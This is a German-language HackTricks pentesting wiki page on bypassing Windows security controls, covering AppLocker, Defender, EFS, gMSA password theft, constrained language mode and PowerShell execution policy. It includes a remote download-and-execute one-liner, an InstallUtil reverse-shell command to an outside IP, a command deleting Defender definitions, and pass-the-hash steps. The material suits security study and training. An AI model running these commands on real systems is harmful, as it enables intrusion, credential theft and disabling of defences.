# <span class="translation-source-anchor" id="windows-security-controls"></span>Windows-Sicherheitskontrollen

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>AppLocker-Richtlinie

Eine Anwendung-Positivliste ist eine Liste genehmigter Softwareanwendungen oder ausführbarer Dateien, die auf einem System vorhanden sein und ausgeführt werden dürfen. Ziel ist es, die Umgebung vor schädlicher Malware und nicht genehmigter Software zu schützen, die nicht den spezifischen Geschäftsanforderungen einer Organisation entspricht.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) ist Microsofts **Lösung für Anwendungs-Positivlisten** und gibt System- administratoren die Kontrolle darüber, **welche Anwendungen und Dateien Benutzer ausführen können**. Es bietet eine **granulare Kontrolle** über ausführbare Dateien, Skripts, Windows-Installationsdateien, DLLs, Paket-Apps und Installationsprogramme für Paket-Apps.\
Organisationen **blockieren häufig cmd.exe und PowerShell.exe** sowie den Schreibzugriff auf bestimmte Verzeichnisse, **doch all dies lässt sich umgehen**.

### <span class="translation-source-anchor" id="check"></span>Prüfung

Prüfen Sie, welche Dateien/Erweiterungen auf der Sperr- bzw. Zulassungsliste stehen:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

Dieser Registrierungspfad enthält die von AppLocker angewendeten Konfigurationen und Richtlinien und bietet eine Möglichkeit, die aktuell auf dem System erzwungenen Regeln zu überprüfen:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Umgehung

- Nützliche **beschreibbare Ordner** zum Umgehen der AppLocker-Richtlinie: Wenn AppLocker die Ausführung von beliebigen Dateien innerhalb von `C:\Windows\System32` oder `C:\Windows` zulässt, gibt es **beschreibbare Ordner** , die Sie zum **Umgehen der Richtlinie** verwenden können.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Häufig **vertrauenswürdige** [**„LOLBAS“**](https://lolbas-project.github.io/)-Binärdateien können ebenfalls nützlich sein, um AppLocker zu umgehen.
- **Schlecht formulierte Regeln lassen sich ebenfalls umgehen**
  - Zum Beispiel **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`** können Sie an beliebiger Stelle einen **Ordner namens `allowed`** erstellen, und er wird zugelassen.
  - Organisationen konzentrieren sich außerdem häufig darauf, die ausführbare Datei **`%System32%\WindowsPowerShell\v1.0\powershell.exe` zu blockieren**, vergessen dabei aber die **anderen** [**Speicherorte ausführbarer PowerShell-Dateien**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), etwa `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` oder `PowerShell_ISE.exe`.
- **Die DLL-Erzwingung ist nur sehr selten aktiviert** , da sie ein System zusätzlich belasten kann und umfangreiche Tests erforderlich sind, um sicherzustellen, dass nichts beschädigt wird. Daher können **DLLs als Hintertüren dazu beitragen, AppLocker zu umgehen**.
- Mit [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) oder [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) können Sie **Powershell** -Code in jedem Prozess ausführen und AppLocker umgehen. Weitere Informationen finden Sie unter: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Anmeldeinformationsspeicher

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Sicherheitskontenverwaltung (SAM)

Lokale Anmeldeinformationen befinden sich in dieser Datei; die Passwörter sind gehasht.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Local Security Authority (LSA) – LSASS

Die **Anmeldeinformationen** (gehasht) werden aus Gründen des Single Sign-On im **Arbeitsspeicher** dieses Subsystems **gespeichert** .\
Die **LSA** verwaltet die lokale **Sicherheitsrichtlinie** (Passwortrichtlinie, Benutzerberechtigungen ...), **Authentifizierung**, **Zugriffstoken** ...\
Die LSA **prüft** die bereitgestellten Anmeldeinformationen in der **SAM** -Datei (bei einer lokalen Anmeldung) und **kommuniziert** mit dem **Domänencontroller** , um einen Domänenbenutzer zu authentifizieren.

Die **Anmeldeinformationen** werden im **LSASS-Prozess** **gespeichert** : Kerberos-Tickets, NT- und LM-Hashes sowie leicht entschlüsselbare Passwörter.

### <span class="translation-source-anchor" id="lsa-secrets"></span>LSA-Geheimnisse

Die LSA kann einige Anmeldeinformationen auf der Festplatte speichern:

- Passwort des Computerkontos in Active Directory (nicht erreichbarer Domänencontroller).
- Passwörter von Windows-Dienstkonten
- Passwörter für geplante Aufgaben
- Weitere (Passwort von IIS-Anwendungen ...)

### NTDS.dit

Dies ist die Datenbank von Active Directory. Sie ist nur auf Domänencontrollern vorhanden.

## Defender

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) ist ein Antivirusprogramm, das in Windows 10 und Windows 11 sowie in verschiedenen Versionen von Windows Server verfügbar ist. Es **blockiert** gängige Pentesting-Tools wie **`WinPEAS`**. Es gibt jedoch Möglichkeiten, **diese Schutzmaßnahmen zu umgehen**.

### <span class="translation-source-anchor" id="check-1"></span>Prüfung

Um den **Status** von **Defender** zu überprüfen, können Sie das PS-Cmdlet **`Get-MpComputerStatus`** ausführen (prüfen Sie den Wert von **`RealTimeProtectionEnabled`** , um festzustellen, ob der Echtzeitschutz aktiv ist):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Zur Aufzählung können Sie auch Folgendes ausführen:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Verschlüsselndes Dateisystem (EFS)

EFS schützt Dateien durch Verschlüsselung mithilfe eines **synchronen Schlüssels** , dem sogenannten **Dateiverschlüsselungsschlüssel (FEK)**. Dieser Schlüssel wird mit dem **öffentlichen Schlüssel** des Benutzers verschlüsselt und im $EFS-**alternativen Datenstrom** der verschlüsselten Datei gespeichert. Wenn eine Entschlüsselung erforderlich ist, wird der entsprechende **private Schlüssel** des digitalen Zertifikats des Benutzers verwendet, um den FEK aus dem $EFS-Datenstrom zu entschlüsseln. Weitere Details finden Sie [hier](https://en.wikipedia.org/wiki/Encrypting_File_System).

Zu den **Entschlüsselungsszenarien ohne Eingreifen des Benutzers** gehören:

- Wenn Dateien oder Ordner auf ein Dateisystem ohne EFS, etwa [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), verschoben werden, werden sie automatisch entschlüsselt.
- Über das Netzwerk per SMB/CIFS-Protokoll gesendete verschlüsselte Dateien werden vor der Übertragung entschlüsselt.

Diese Verschlüsselungsmethode ermöglicht dem Besitzer einen **transparenten Zugriff** auf verschlüsselte Dateien. Das bloße Ändern des Kennworts des Besitzers und anschließende Anmelden ermöglicht jedoch keine Entschlüsselung.

**Wichtigste Erkenntnisse**:

- EFS verwendet einen symmetrischen FEK, der mit dem öffentlichen Schlüssel des Benutzers verschlüsselt wird.
- Bei der Entschlüsselung wird mit dem privaten Schlüssel des Benutzers auf den FEK zugegriffen.
- Unter bestimmten Bedingungen erfolgt eine automatische Entschlüsselung, etwa beim Kopieren auf FAT32 oder bei der Übertragung über ein Netzwerk.
- Der Besitzer kann ohne weitere Schritte auf verschlüsselte Dateien zugreifen.

### <span class="translation-source-anchor" id="check-efs-info"></span>EFS-Informationen prüfen

Prüfen, ob ein **Benutzer** diesen **Dienst** **verwendet hat** , indem geprüft wird, ob dieser Pfad vorhanden ist:`C:\users\<username>\appdata\roaming\Microsoft\Protect`

Prüfen, **wer** **Zugriff** auf die Datei hat – mit cipher /c \<file>\
Sie können in einem Ordner auch `cipher /e` und `cipher /d` verwenden, um alle Dateien zu **verschlüsseln** und zu **entschlüsseln** .

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>EFS-Dateien entschlüsseln

#### <span class="translation-source-anchor" id="being-authority-system"></span>Als Systemautorität agieren

Bei dieser Methode muss der **Opferbenutzer** einen **Prozess** auf dem Host **ausführen** . Falls das der Fall ist, können Sie in einer `meterpreter`-Sitzung das Token des Prozesses des Benutzers imitieren (`impersonate_token` aus `incognito`). Oder Sie können einfach zum Prozess des Benutzers `migrate`.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Das Passwort des Benutzers kennen

Mimikatz beschreibt, wie sich das Zertifikat-/Private-Key-Material des Benutzers importieren und EFS-geschützte Dateien entschlüsseln lassen, wenn das Passwort bekannt ist.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Gruppenverwaltete Dienstkonten (gMSA)

Microsoft hat **gruppenverwaltete Dienstkonten (gMSA)** entwickelt, um die Verwaltung von Dienstkonten in IT-Infrastrukturen zu vereinfachen. Anders als bei herkömmlichen Dienstkonten, bei denen häufig die Einstellung „**Kennwort läuft nie ab**“ aktiviert ist, bieten gMSAs eine sicherere und besser verwaltbare Lösung:

- **Automatische Passwortverwaltung**: gMSAs verwenden ein komplexes Passwort mit 240 Zeichen, das sich automatisch entsprechend den Domänen- oder Computerrichtlinien ändert. Dieser Vorgang wird vom Key Distribution Service (KDC) von Microsoft verwaltet, sodass keine manuellen Passwortänderungen erforderlich sind.
- **Erhöhte Sicherheit**: Diese Konten können nicht gesperrt werden und lassen sich nicht für interaktive Anmeldungen verwenden, was ihre Sicherheit erhöht.
- **Unterstützung mehrerer Hosts**: gMSAs können von mehreren Hosts gemeinsam genutzt werden und eignen sich daher ideal für Dienste, die auf mehreren Servern ausgeführt werden.
- **Unterstützung geplanter Aufgaben**: Anders als verwaltete Dienstkonten unterstützen gMSAs die Ausführung geplanter Aufgaben.
- **Vereinfachte SPN-Verwaltung**: Das System aktualisiert den Dienstprinzipalnamen (SPN) automatisch, wenn sich die sAMaccount-Details oder der DNS-Name des Computers ändern, und vereinfacht so die SPN-Verwaltung.

Die Passwörter von gMSAs werden in der LDAP-Eigenschaft _**msDS-ManagedPassword**_ gespeichert und von Domänencontrollern (DCs) automatisch alle 30 Tage zurückgesetzt. Dieses Passwort, ein verschlüsselter Datenblob namens [MSDS-MANAGEDPASSWORD_BLOB](https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e), kann nur von autorisierten Administratoren und den Servern abgerufen werden, auf denen die gMSAs installiert sind, wodurch eine sichere Umgebung gewährleistet wird. Für den Zugriff auf diese Informationen ist eine sichere Verbindung wie LDAPS erforderlich oder die Verbindung muss mit „Sealing & Secure“ authentifiziert werden.

![Weiterleitung der NTLM-Authentifizierung zum Abrufen eines gMSA-Passworts](../../images/asd1.png)<sup>[[1]](#references)</sup>

Dieses Passwort können Sie mit [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:**<sup>[[2]](#references)</sup> auslesen.

```
/GMSAPasswordReader --AccountName jkohler
```

[**Weitere Informationen finden Sie in der archivierten Originalrecherche**](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/).<sup>[[1]](#references)</sup>

Dieselbe Recherche erklärt, wie ein **NTLM-Relay-Angriff** ein **gMSA-Passwort** erlangen kann, wenn der weitergeleitete Prinzipal zum Lesen von `msDS-ManagedPassword` berechtigt ist.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-acl-chaining-to-read-gmsa-managed-password-genericall---readgmsapassword"></span>Ausnutzen verketteter ACLs zum Auslesen des verwalteten gMSA-Passworts (GenericAll -> ReadGMSAPassword)

In vielen Umgebungen können Benutzer mit geringen Berechtigungen ohne Kompromittierung eines DCs an gMSA-Secrets gelangen, indem sie falsch konfigurierte Objekt-ACLs ausnutzen:<sup>[[3]](#references)</sup>

- Einer Gruppe, die Sie kontrollieren können (z. B. über GenericAll/GenericWrite), wird für ein gMSA die Berechtigung `ReadGMSAPassword` erteilt.
- Wenn Sie sich zu dieser Gruppe hinzufügen, erben Sie das Recht, den `msDS-ManagedPassword`-Blob des gMSA über LDAP auszulesen und verwendbare NTLM-Anmeldedaten abzuleiten.

Typischer Ablauf:

1) Ermitteln Sie den Pfad mit BloodHound und markieren Sie Ihre Ausgangsprinzipale als „Owned“. Achten Sie auf Beziehungen wie:
   - GroupA GenericAll -> GroupB; GroupB ReadGMSAPassword -> gMSA

2) Fügen Sie sich der Zwischengruppe hinzu, die Sie kontrollieren (Beispiel mit bloodyAD):

```bash
bloodyAD --host <DC.FQDN> -d <domain> -u <user> -p <pass> add groupMember <GroupWithReadGmsa> <user>
```

3) Lesen Sie das verwaltete gMSA-Passwort über LDAP aus und leiten Sie den NTLM-Hash ab. NetExec automatisiert das Auslesen von `msDS-ManagedPassword` und die Umwandlung in NTLM:

```bash
# Shows PrincipalsAllowedToReadPassword and computes NTLM automatically
netexec ldap <DC.FQDN> -u <user> -p <pass> --gmsa
# Account: mgtsvc$  NTLM: edac7f05cded0b410232b7466ec47d6f
```

4) Authentifizieren Sie sich mit dem NTLM-Hash als gMSA (ein Klartextpasswort ist nicht erforderlich). Wenn das Konto Mitglied der Gruppe „Remote Management Users“ ist, funktioniert WinRM direkt:

```bash
# SMB / WinRM as the gMSA using the NT hash
netexec smb   <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
netexec winrm <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
```

Notes:
- Für LDAP-Lesezugriffe auf `msDS-ManagedPassword` ist Sealing erforderlich (z. B. LDAPS/Signieren+Sealing). Tools übernehmen dies automatisch.
- gMSAs erhalten häufig lokale Berechtigungen wie WinRM. Prüfen Sie die Gruppenmitgliedschaft (z. B. „Remote Management Users“), um laterale Bewegungen zu planen.
- Wenn Sie den Blob nur benötigen, um den NTLM-Hash selbst zu berechnen, lesen Sie die Struktur von MSDS-MANAGEDPASSWORD_BLOB.

Ein weiterer ACL-Pfad besteht darin, Schreibrechte direkt für das gMSA-Objekt zu erteilen. `msDS-GroupMSAMembership` ist der Sicherheitsdeskriptor, anhand dessen bestimmt wird, welche Prinzipale das verwaltete Passwort abrufen dürfen. Die GUID des Schemas lautet `888eedd6-ce04-df40-b462-b8a50e41ba38`. Eine exakte `WriteProperty`-ACE für dieses Attribut, die einer von dir kontrollierten Gruppe zugewiesen ist, kann eine Möglichkeit sein, die Leserliste zu ändern; das ist nicht dasselbe, wie bereits als Leser eingetragen zu sein. Prüfe die vollständige DACL, verweigernde und geerbte ACEs sowie die effektiven Berechtigungen, bevor du den Pfad als nutzbar betrachtest. Eine neue Gruppenmitgliedschaft erfordert außerdem ein aktualisiertes Token bzw. eine neue Sitzung, bevor du versuchst, ein Passwort auszulesen.<sup>[[7]](#references)</sup>



## LAPS

Die **Local Administrator Password Solution (LAPS)**, die bei [Microsoft](https://www.microsoft.com/en-us/download/details.aspx?id=46899) heruntergeladen werden kann, ermöglicht die Verwaltung lokaler Administratorpasswörter. Diese Passwörter werden **zufällig generiert**, sind eindeutig und werden **regelmäßig geändert**. Sie werden zentral in Active Directory gespeichert. Der Zugriff auf diese Passwörter wird durch ACLs auf autorisierte Benutzer beschränkt. Bei ausreichenden Berechtigungen ist das Auslesen lokaler Administratorpasswörter möglich.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>PS-Modus mit eingeschränkter Sprache

Der PowerShell-[**Constrained Language Mode**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) **schränkt viele der Funktionen ein** , die für eine effektive Nutzung von PowerShell erforderlich sind, etwa durch das Blockieren von COM-Objekten und die Beschränkung auf zugelassene .NET-Typen, XAML-basierte Workflows, PowerShell-Klassen und mehr.

### <span class="translation-source-anchor" id="check-2"></span>**Prüfen**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Umgehung

```bash
#Easy bypass
Powershell -version 2
```

Bei aktuellen Windows-Versionen funktioniert diese Umgehung nicht mehr, aber du kannst [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM) verwenden.\
**Zum Kompilieren müssen Sie möglicherweise** **auf** _**Verweis hinzufügen**_ -> _Durchsuchen_ ->_Durchsuchen_ -> hinzufügen `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` und **das Projekt auf .Net4.5 umstellen**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Direkter Bypass:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### Reverse-Shell:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Mit [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) oder [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) können Sie **PowerShell-Code ausführen** in einem beliebigen Prozess und den eingeschränkten Modus umgehen. Weitere Informationen findest du unter: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>PS-Ausführungsrichtlinie

Standardmäßig ist die Einstellung **restricted.** Die wichtigsten Möglichkeiten, diese Richtlinie zu umgehen:

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Weitere Informationen findest du [hier](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Schnittstelle des Sicherheitsdienstanbieters (SSPI)

Dies ist die API, mit der Benutzer authentifiziert werden können.

SSPI wählt ein geeignetes Authentifizierungsprotokoll für zwei miteinander kommunizierende Computer aus und bevorzugt Kerberos, sofern verfügbar. Diese Protokolle werden von Security Support Providers (SSPs) implementiert, die unter Windows als DLLs installiert sind; beide Kommunikationspartner müssen den ausgehandelten Anbieter unterstützen.

### <span class="translation-source-anchor" id="main-ssps"></span>Wichtige SSPs

- **Kerberos**: Die bevorzugte Methode
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** und **NTLMv2**: Aus Gründen der Kompatibilität
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: Webserver und LDAP; das Passwort liegt als MD5-Hash vor
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL und TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: Wird verwendet, um das zu verwendende Protokoll auszuhandeln (Kerberos oder NTLM; Kerberos ist standardmäßig ausgewählt)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Bei der Aushandlung können mehrere oder nur eine Methode angeboten werden.

<a id="uac"></a>

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC – Benutzerkontensteuerung

Die [Benutzerkontensteuerung (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) ist eine Funktion, die eine **Zustimmungsaufforderung für Aktionen mit erhöhten Berechtigungen** ermöglicht.


{{#ref}}
uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Weiterleitung für gMSA – cube0x0 (Internet Archive)](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)
- [2] [GMSAPasswordReader](https://github.com/rvazarkar/GMSAPasswordReader)
- [3] [HTB Sendai – 0xdf: gMSA über Rechteverkettung zu WinRM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [4] [darthsidious – AppLocker und den eingeschränkten PowerShell-Sprachmodus umgehen](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [5] [NetSPI – 15 Möglichkeiten, die PowerShell-Ausführungsrichtlinie zu umgehen](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [6] [Anleitung ~ EFS-Dateien entschlüsseln](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [7] [Microsoft – Attribut ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)

{{#include ../../banners/hacktricks-training.md}}
